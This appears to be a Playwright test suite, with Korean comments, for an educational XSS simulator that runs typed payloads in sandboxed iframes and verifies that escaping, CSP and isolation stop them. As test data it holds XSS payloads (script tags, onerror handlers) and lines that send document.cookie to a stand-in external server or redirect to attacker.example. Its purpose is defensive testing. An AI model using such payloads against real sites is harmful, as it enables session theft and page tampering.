import { createServer } from "node:http";
import type { AddressInfo } from "node:net";
import { expect, type Page, test } from "@playwright/test";
import { SIM_TEXT } from "../src/features/xss-simulation/i18n";
import { PRESETS } from "../src/features/xss-simulation/model/presets";
import { startLocalSite } from "./localSite";

const KO = SIM_TEXT.ko;
/** 코드가 돌아야만 남는 로그 */
const RAN = ["exec", "dialog", "read", "tamper", "popup", "console"];

const open = async (page: Page, locale = "ko") => {
  await page.goto(`/${locale}/simulator`);
  await expect(page.locator(".cm-content")).toBeVisible();
};
const run = (page: Page) =>
  page.getByRole("button", { name: new RegExp(`^${KO.run}`) }).click();
const pickExample = (page: Page, label: string) =>
  page
    .getByRole("navigation", { name: KO.examples })
    .getByRole("button", { name: label })
    .click();
const pickDefense = (page: Page, label: string) =>
  page
    .getByRole("group", { name: KO.defense })
    .getByRole("button", { name: label })
    .click();
const typeCode = async (page: Page, code: string) => {
  await page.locator(".cm-content").click();
  await page.keyboard.press("ControlOrMeta+A");
  await page.keyboard.insertText(code);
};
const verdict = (page: Page) => page.getByTestId("verdict").first();
const kinds = (page: Page) =>
  page
    .getByTestId("pane")
    .first()
    .locator("[role=log] li[data-kind]")
    .evaluateAll(items => items.map(item => item.getAttribute("data-kind")));
const logText = (page: Page) =>
  page.getByTestId("pane").first().getByRole("log").innerText();
/** 가짜 페이지가 도는 안쪽 iframe */
const fakePage = (page: Page) =>
  page.frameLocator("iframe").frameLocator("iframe");

/** 요청이 실제로 닿았는지 세는, 바깥 사이트 역할의 서버 */
const startExternal = async () => {
  const hits: string[] = [];
  const server = createServer((request, response) => {
    hits.push(request.url ?? "");
    response.writeHead(200, { "Content-Type": "text/html" });
    response.end("<h1>EXTERNAL</h1>");
  });
  await new Promise<void>(resolve => {
    server.listen(0, "127.0.0.1", resolve);
  });
  const { port } = server.address() as AddressInfo;
  return {
    origin: `http://127.0.0.1:${port}`,
    hits,
    close: () => server.close(),
  };
};

test("누르기 전에는 아무것도 실행하지 않고, 주소로 받은 코드도 쓰지 않는다", async ({
  page,
}) => {
  const hostile = encodeURIComponent("<script>window.top.pwned=1</script>");
  await page.goto(
    `/ko/simulator?code=${hostile}&payload=${hostile}#${hostile}`
  );
  await expect(page.locator(".cm-content")).toHaveText(PRESETS[0].payload);
  await expect(verdict(page)).toHaveAttribute("data-verdict", "idle");
  await page.waitForTimeout(500);
  await expect(page.locator("iframe")).toHaveCount(0);
  expect(await page.evaluate(() => "pwned" in window)).toBe(false);
  // 시뮬레이터에는 광고를 두지 않는다.
  await expect(page.locator("ins.adsbygoogle")).toHaveCount(0);
});

for (const preset of PRESETS) {
  test(`예시 "${preset.label.ko}": 취약한 설정에서 실행되고 이스케이프하면 실행되지 않는다`, async ({
    page,
  }) => {
    await open(page);
    await pickExample(page, preset.label.ko);
    await run(page);
    if (preset.id === "javascript-url") {
      await expect(verdict(page)).toHaveAttribute("data-verdict", "armed");
      await fakePage(page).locator("main a").click();
    }
    await expect(verdict(page)).toHaveAttribute("data-verdict", "executed");
    await expect(verdict(page)).toContainText(KO.verdicts.executed);
    expect((await kinds(page)).filter(kind => RAN.includes(kind!))).not.toEqual(
      []
    );
    await expect(page.locator("iframe")).toHaveAttribute(
      "sandbox",
      "allow-scripts"
    );

    await pickDefense(page, KO.defenses.escape);
    // 설정을 바꾸면 지난 결과를 지우고, 다시 누를 때까지 실행하지 않는다.
    await expect(verdict(page)).toHaveAttribute("data-verdict", "idle");
    await expect(page.locator("iframe")).toHaveCount(0);
    await run(page);
    await expect(verdict(page)).toHaveAttribute(
      "data-verdict",
      preset.context === "href" ? "inert" : "text"
    );
    await page.waitForTimeout(400);
    expect((await kinds(page)).filter(kind => RAN.includes(kind!))).toEqual([]);
  });
}

test("가짜 쿠키만 읽히고, 페이지를 바꾸면 로그에 남는다", async ({ page }) => {
  await open(page);
  await run(page);
  await expect(page.getByRole("group", { name: KO.alertTitle })).toContainText(
    "FAKE-SESSION-0000"
  );
  await page.getByRole("button", { name: KO.alertClose }).click();
  await expect(page.getByRole("group", { name: KO.alertTitle })).toBeHidden();

  await pickExample(page, "이미지 onerror");
  await run(page);
  await expect(fakePage(page).locator("h1")).toHaveText("HACKED");
  await expect(page.getByRole("log")).toContainText(KO.events.tamper);
});

test("CSP 방어는 인라인 코드를 막지만 script 문자열 탈출은 막지 못한다", async ({
  page,
}) => {
  await open(page);
  await pickDefense(page, KO.defenses.csp);
  await run(page);
  await expect(verdict(page)).toHaveAttribute("data-verdict", "blocked");
  expect(await kinds(page)).toContain("csp");
  expect((await kinds(page)).filter(kind => RAN.includes(kind!))).toEqual([]);

  // nonce가 붙은 페이지의 script 안에 끼어든 코드는 그대로 실행된다.
  await pickExample(page, "script 문자열 탈출");
  await pickDefense(page, KO.defenses.csp);
  await run(page);
  await expect(verdict(page)).toHaveAttribute("data-verdict", "executed");
});

test("innerHTML로 넣은 script는 실행되지 않고 onerror는 실행된다", async ({
  page,
}) => {
  await open(page);
  await pickExample(page, "innerHTML 삽입");
  await typeCode(page, "<script>alert(1)</script>");
  await run(page);
  await expect(verdict(page)).toHaveAttribute("data-verdict", "inert");
  expect(await kinds(page)).toEqual([]);
  // 주소의 # 뒤에서 실제로 읽은 값이다.
  await expect(fakePage(page).locator("#out script")).toHaveCount(1);
});

test("입력한 코드는 우리 사이트의 쿠키, 저장소, DOM, 주소에 닿지 못한다", async ({
  page,
  context,
  baseURL,
}) => {
  await context.addCookies([
    { name: "real_secret", value: "TOPSECRET-COOKIE", url: baseURL! },
  ]);
  await open(page);
  await page.evaluate(() =>
    window.localStorage.setItem("real_token", "TOPSECRET-STORAGE")
  );
  const probes = [
    "top.document.cookie",
    "parent.parent.document.body.innerHTML",
    "parent.document.title",
    "top.localStorage.getItem('real_token')",
    "top.location.href",
    "top.location = 'https://attacker.example/'",
    "parent.location = 'https://attacker.example/'",
    "Object.getOwnPropertyDescriptor(Document.prototype, 'cookie').get.call(document)",
    "indexedDB.open('x')",
    "self.origin",
  ];
  await typeCode(
    page,
    `<script>${probes
      .map(
        (probe, index) =>
          `try { alert("p${index} ok " + (${probe})) } catch (e) { alert("p${index} " + e.name) }`
      )
      .join(";")}</script>`
  );
  const url = page.url();
  await run(page);
  await expect(verdict(page)).toHaveAttribute("data-verdict", "executed");
  await expect(page.getByRole("log")).toContainText("p9 ok null");
  const log = await logText(page);
  for (const index of [0, 1, 2, 3, 4, 5, 6, 7, 8]) {
    // 모두 브라우저가 SecurityError로 막는다.
    expect(log).toContain(`p${index} SecurityError`);
  }
  expect(log).not.toContain("TOPSECRET");
  expect(page.url()).toBe(url);
  // 팝업도 열리지 않는다.
  expect(context.pages()).toHaveLength(1);
});

test("외부로 요청이 나가지 않고 외부 이동이 막힌다", async ({
  page,
  context,
}) => {
  const external = await startExternal();
  const E = external.origin;
  const finished: string[] = [];
  page.on("requestfinished", request => {
    if (request.url().startsWith(E)) finished.push(request.url());
  });
  await open(page);
  const url = page.url();

  const attempts = [
    // 요청
    `<img src="${E}/img"><script src="${E}/script.js"></script>
     <link rel="stylesheet" href="${E}/style.css"><link rel="prefetch" href="${E}/prefetch">
     <style>@import "${E}/import.css"; body { background: url(${E}/bg.png) }</style>
     <iframe src="${E}/frame"></iframe><object data="${E}/object"></object>
     <video src="${E}/video"></video><a ping="${E}/ping" href="#" id="p">p</a>
     <script>
       fetch("${E}/fetch?c=" + document.cookie).catch(function () {});
       navigator.sendBeacon("${E}/beacon", "x");
       var x = new XMLHttpRequest(); x.open("GET", "${E}/xhr"); x.send();
       new Image().src = "${E}/image";
       try { new WebSocket("${E.replace("http", "ws")}/ws") } catch (e) {}
       try { new EventSource("${E}/events") } catch (e) {}
       try { new Worker("data:text/javascript,fetch('${E}/worker')") } catch (e) {}
       window.open("${E}/popup");
       document.getElementById("p").click();
     </script>`,
    // 이동
    `<script>location.href = "${E}/location"</script>`,
    `<script>location.replace("${E}/replace")</script>`,
    `<meta http-equiv="refresh" content="0;url=${E}/refresh">`,
    `<a id="a" href="${E}/link">x</a><script>document.getElementById("a").click()</script>`,
    `<a id="a" target="_blank" href="${E}/blank">x</a><script>document.getElementById("a").click()</script>`,
    `<a id="a" target="_top" href="${E}/top">x</a><script>document.getElementById("a").click()</script>`,
    `<form id="f" action="${E}/form" method="post"><input name="a" value="b"></form><script>document.getElementById("f").submit()</script>`,
    `<iframe srcdoc="<script>fetch('${E}/nested'); location.href='${E}/nested-nav'</script>"></iframe>`,
    `<script>location.href = "data:text/html,<script>fetch('${E}/data')<\\/script>"</script>`,
  ];
  for (const [index, code] of attempts.entries()) {
    await typeCode(page, code);
    await run(page);
    await expect(verdict(page)).not.toHaveAttribute("data-verdict", "running");
    await page.waitForTimeout(700);
    const seen = await kinds(page);
    if (index === 0) {
      expect(seen).toContain("request");
      expect(seen).toContain("popup");
    }
    if ([1, 2, 3, 4].includes(index)) {
      expect(seen, code).toContain("navigate");
      await expect(page.getByText(KO.navigationBlocked)).toBeVisible();
    }
  }
  external.close();
  expect(external.hits).toEqual([]);
  expect(finished).toEqual([]);
  expect(page.url()).toBe(url);
  expect(context.pages()).toHaveLength(1);
});

test("위조한 메시지는 결과를 바꾸지 못하고, 받은 값은 글자로만 그린다", async ({
  page,
}) => {
  await open(page);
  await page.evaluate(() =>
    window.addEventListener("message", event =>
      Object.assign(window, { simKey: event.data.sim })
    )
  );
  await pickDefense(page, KO.defenses.escape);
  await run(page);
  await expect(verdict(page)).toHaveAttribute("data-verdict", "text");

  // 우리 화면이나 다른 iframe이 같은 모양의 메시지를 보내도 source가 달라 버린다.
  const key = await page.evaluate(
    () => (window as unknown as { simKey: string }).simKey
  );
  expect(key).toMatch(/^sim_/);
  const forged = { sim: key, kind: "exec", detail: "forged" };
  const site = await startLocalSite();
  const rogue = site.publish(
    `<script>parent.postMessage(${JSON.stringify(
      forged
    )}, "*");document.title="sent"</script>`
  );
  await page.evaluate(
    ([message, src]) => {
      window.postMessage(message, "*");
      const frame = document.createElement("iframe");
      frame.setAttribute("sandbox", "allow-scripts");
      frame.src = src;
      document.body.appendChild(frame);
    },
    [forged, rogue] as const
  );
  await expect.poll(() => page.frame({ url: rogue })?.title()).toBe("sent");
  site.close();
  await page.waitForTimeout(500);
  await expect(verdict(page)).toHaveAttribute("data-verdict", "text");
  expect(await logText(page)).not.toContain("forged");

  // 안쪽 코드가 바깥 iframe을 건너뛰고 직접 보내도 버린다. 정해지지 않은 종류도 버린다.
  await pickDefense(page, KO.defenses.none);
  await typeCode(
    page,
    `<script>
      var key = Object.getOwnPropertyNames(window).filter(function (n) { return /^sim_/.test(n) })[0];
      top.postMessage({ sim: key, kind: "navigate", detail: "direct-to-top" }, "*");
      parent.postMessage({ sim: key, kind: "verdict", detail: "unknown-kind" }, "*");
      parent.postMessage({ sim: key, kind: "console", detail: { toString: null } }, "*");
      alert('<img src=x onerror="top.pwned=1"><script>top.pwned=1<\\/script>');
      for (var i = 0; i < 3000; i++) alert("flood " + i);
    </script>`
  );
  await run(page);
  await expect(page.getByRole("log")).toContainText("flood 5");
  await page.waitForTimeout(500);
  const log = await logText(page);
  expect(log).not.toContain("direct-to-top");
  expect(log).not.toContain("unknown-kind");
  // HTML처럼 생긴 값도 글자로만 보인다.
  expect(log).toContain('<img src=x onerror="top.pwned=1">');
  await expect(page.locator("main img[src='x']")).toHaveCount(0);
  expect(await page.evaluate(() => "pwned" in window)).toBe(false);
  // 로그는 정한 수를 넘지 않는다.
  expect(await page.getByRole("log").locator("li").count()).toBeLessThanOrEqual(
    100
  );
});

test("안전한 출력과 나란히 비교한다", async ({ page }) => {
  await open(page);
  await page.getByRole("switch", { name: KO.compare }).click();
  await run(page);
  const panes = page.getByTestId("pane");
  await expect(panes).toHaveCount(2);
  await expect(panes.nth(0).getByTestId("verdict")).toHaveAttribute(
    "data-verdict",
    "executed"
  );
  await expect(panes.nth(1).getByTestId("verdict")).toHaveAttribute(
    "data-verdict",
    "text"
  );
  await expect(panes.nth(1).getByRole("log")).toContainText(KO.logEmpty);
});

test("중지하면 실행 화면을 치우고, 되돌리기와 초기화가 동작한다", async ({
  page,
}) => {
  await open(page);
  await typeCode(
    page,
    "<script>setInterval(function () { alert(1) }, 50)</script>"
  );
  await expect(page.getByRole("button", { name: KO.revert })).toBeEnabled();
  await run(page);
  await expect(verdict(page)).toHaveAttribute("data-verdict", "executed");
  await page.getByRole("button", { name: KO.stop }).click();
  await expect(page.locator("iframe")).toHaveCount(0);

  await page.getByRole("button", { name: KO.revert }).click();
  await expect(page.locator(".cm-content")).toHaveText(PRESETS[0].payload);
  await expect(page.getByRole("button", { name: KO.revert })).toBeDisabled();

  await pickExample(page, "필터 우회");
  await page.getByRole("button", { name: KO.reset }).click();
  await expect(page.locator(".cm-content")).toHaveText(PRESETS[0].payload);
  await expect(verdict(page)).toHaveAttribute("data-verdict", "idle");
});

test("키보드로 예시를 고르고 Ctrl+Enter로 실행한다", async ({ page }) => {
  await open(page);
  const examples = page
    .getByRole("navigation", { name: KO.examples })
    .getByRole("button");
  await examples.first().focus();
  await page.keyboard.press("ArrowDown");
  await expect(examples.nth(1)).toBeFocused();
  await page.keyboard.press("Enter");
  await expect(examples.nth(1)).toHaveAttribute("aria-pressed", "true");
  await expect(page.locator(".cm-content")).toHaveText(PRESETS[1].payload);

  // 편집기 안의 Tab은 들여쓰고, Esc 다음의 Tab으로 빠져나온다.
  await page.locator(".cm-content").click();
  await page.keyboard.press("Tab");
  await expect(page.locator(".cm-content")).toBeFocused();
  await page.keyboard.press("ControlOrMeta+Z");
  await page.keyboard.press("Escape");
  await page.keyboard.press("Tab");
  await expect(page.locator(".cm-content")).not.toBeFocused();

  await page.locator(".cm-content").click();
  await page.keyboard.press("Control+Enter");
  await expect(verdict(page)).toHaveAttribute("data-verdict", "executed");
  await expect(page.locator(".cm-content")).toHaveText(PRESETS[1].payload);
});

test("설정을 고르거나 실행해도 칸의 자리가 움직이지 않는다", async ({
  page,
}) => {
  await page.setViewportSize({ width: 1366, height: 768 });
  await open(page);
  const boxes = () =>
    page.evaluate(() =>
      ["sim-editor", "sim-source", "sim-result"].map(id => {
        const box = document
          .getElementById(id)!
          .closest("section")!
          .getBoundingClientRect();
        return [box.x, box.y, box.width, box.height].map(Math.round).join(",");
      })
    );
  const before = await boxes();
  for (const [group, labels] of [
    [KO.flow, Object.values(KO.flows)],
    [KO.context, Object.values(KO.contexts)],
    [KO.defense, Object.values(KO.defenses)],
  ] as const) {
    for (const label of labels) {
      await page
        .getByRole("group", { name: group })
        .getByRole("button", { name: label, exact: true })
        .click();
      expect(await boxes(), `${group}: ${label}`).toEqual(before);
    }
  }
  for (const preset of PRESETS) {
    await pickExample(page, preset.label.ko);
    await run(page);
    await expect(verdict(page)).not.toHaveAttribute("data-verdict", "running");
    expect(await boxes(), preset.id).toEqual(before);
  }
  // PC에서는 화면 안에 다 들어온다.
  expect(
    await page.evaluate(
      () =>
        document.documentElement.scrollHeight <= window.innerHeight &&
        document.documentElement.scrollWidth <= window.innerWidth
    )
  ).toBe(true);
});

for (const locale of ["ko", "en", "ja", "zh"] as const) {
  test(`${locale}: 문구가 번역되고 좁은 화면에서 옆으로 넘치지 않는다`, async ({
    page,
  }) => {
    const text = SIM_TEXT[locale];
    await page.setViewportSize({ width: 390, height: 844 });
    await page.goto(`/${locale}/simulator`);
    await expect(page.locator("h1")).toHaveText(text.title);
    await page
      .getByRole("button", { name: new RegExp(`^${text.run}`) })
      .click();
    await expect(verdict(page)).toContainText(text.verdicts.executed);
    await expect(page.getByRole("log")).toContainText(text.events.dialog);
    await expect(
      page.frameLocator("iframe").frameLocator("iframe").locator("h2")
    ).toHaveText(text.page.comments);
    expect(
      await page.evaluate(
        () =>
          document.documentElement.scrollWidth <=
          document.documentElement.clientWidth
      )
    ).toBe(true);
  });
}

test("언어를 바꾸면 화면이 그 언어로 바뀌고 다시 실행하지 않는다", async ({
  page,
}) => {
  await open(page);
  await run(page);
  await expect(verdict(page)).toHaveAttribute("data-verdict", "executed");
  await page.locator(".site-language").getByText("English").click();
  await expect(page).toHaveURL(/\/en\/simulator$/);
  await expect(page.locator("h1")).toHaveText(SIM_TEXT.en.title);
  await expect(verdict(page)).toHaveAttribute("data-verdict", "idle");
  await expect(page.locator("iframe")).toHaveCount(0);
  await expect(page.locator('meta[name="description"]')).toHaveAttribute(
    "content",
    /isolated iframe/
  );
});
